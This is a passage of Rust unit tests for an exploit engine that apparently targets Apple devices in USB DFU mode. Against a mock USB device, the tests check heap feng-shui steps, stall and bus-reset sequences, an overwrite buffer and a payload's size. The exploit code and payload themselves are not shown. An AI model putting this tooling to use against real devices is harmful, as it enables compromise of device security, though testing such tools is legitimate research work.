            assert!(engine.run().is_ok(), "Run {} failed", run);
            assert!(engine.done, "Run {} not done", run);
        }
    }

    #[test]
    fn test_recovery_from_expected_stall() {
        let mock = MockUsbDevice::new();
        let mut engine = ExploitEngine::new(mock);
        engine.phase = ExploitPhase::HeapFengShui;
        engine.substep = 0;
        engine.serial_idx = 0x03;
        let r = engine.step().unwrap();
        assert_eq!(r, StepResult::Continue);
        assert_eq!(engine.substep, 1);
    }

    #[test]
    fn test_feng_shui_retry_on_stall() {
        let mut mock = MockUsbDevice::new();
        // Stall at token 5 (second feng shui request's recv_in)
        mock.inject_stall_at = Some(5);
        let mut engine = ExploitEngine::new(mock);
        engine.phase = ExploitPhase::HeapFengShui;
        engine.substep = 0;
        engine.serial_idx = 0x03;
        let _ = engine.step().unwrap(); // stall request
        assert_eq!(engine.substep, 1);
        // First feng shui should succeed
        let _ = engine.step().unwrap();
        assert_eq!(engine.feng_shui_successes, 1);
    }

    #[test]
    fn test_feng_shui_attempts_limited() {
        let mut mock = MockUsbDevice::new();
        // Make feng shui IN stall (after the initial stall request succeeds)
        mock.inject_stall_at = Some(4);
        let mut engine = ExploitEngine::new(mock);
        engine.phase = ExploitPhase::HeapFengShui;
        engine.substep = 0;
        engine.serial_idx = 0x03;
        engine.feng_shui_attempts = 1999;
        let _ = engine.step().unwrap(); // stall request (substep 0)
        // Stalled feng shui requests don't increment success, so attempts grow
        for _ in 0..5 {
            let r = engine.step();
            if r.is_err() { break; }
        }
        assert!(engine.feng_shui_attempts > 0);
    }

    #[test]
    fn test_error_timeout_propagation() {
        let mut mock = MockUsbDevice::new();
        mock.inject_timeout_at = Some(1);
        let mut engine = ExploitEngine::new(mock);
        let result = engine.step();
        assert!(result.is_err());
    }

    #[test]
    fn test_bus_reset_before_feng_shui() {
        let mock = MockUsbDevice::new();
        let mut engine = ExploitEngine::new(mock);
        engine.run().unwrap();
        // Count bus resets in token log
        let log = &engine.host.token_log;
        let len = engine.host.token_log_len;
        let reset_count = (0..len)
            .filter(|&i| matches!(log[i], Some(TokenKind::BusReset)))
            .count();
        assert!(reset_count >= 3, "Need at least 3 bus resets, got {}", reset_count);
    }

    #[test]
    fn test_multi_out_in_single_transfer() {
        let mut mock = MockUsbDevice::new();
        // Simulate: SETUP(0x21,1,0x40) + OUT(0xcc) + OUT(0xcc) + IN ZLP
        mock.send_setup(0x21, 0x01, 0x0000, 0x0000, 0x40).unwrap();
        mock.send_out(&[0xccu8; 0x40]).unwrap();
        mock.send_out(&[0xccu8; 0x40]).unwrap();
        mock.recv_in(&mut []).unwrap();
        // Verify token log
        let log = &mock.token_log;
        assert!(matches!(log[0], Some(TokenKind::Setup { bm_req: 0x21, .. })));
        assert!(matches!(log[1], Some(TokenKind::Out { len: 0x40, .. })));
        assert!(matches!(log[2], Some(TokenKind::Out { len: 0x40, .. })));
        assert!(matches!(log[3], Some(TokenKind::In { len: 0, .. })));
    }

    #[test]
    fn test_device_descriptor_parse() {
        let raw: [u8; 18] = [
            0x12, 0x01, 0x00, 0x02, 0x00, 0x00, 0x00, 0x40,
            0xac, 0x05, 0x27, 0x12, 0x00, 0x01, 0x01, 0x02,
            0x03, 0x01,
        ];
        let desc = DeviceDescriptor::parse(&raw);
        assert_eq!(desc.id_vendor, 0x05ac);
        assert_eq!(desc.id_product, 0x1227);
        assert_eq!(desc.i_serial_number, 0x03);
    }

    #[test]
    fn test_overwrite_data() {
        assert_eq!(OVERWRITE[0x2C], 0x00);
        assert_eq!(OVERWRITE[0x2D], 0x00);
        assert_eq!(OVERWRITE[0x2E], 0x00);
        assert_eq!(OVERWRITE[0x2F], 0x34);
    }

    #[test]
    fn test_payload_size() {
        assert_eq!(PAYLOAD_8942.len(), 640);
    }

    #[test]
    fn test_mock_token_log_capacity() {
        let mut mock = MockUsbDevice::new();
        for _ in 0..10000 {
            mock.delay_us(1);
        }
        assert!(mock.token_log_len <= 8192);
    }
}
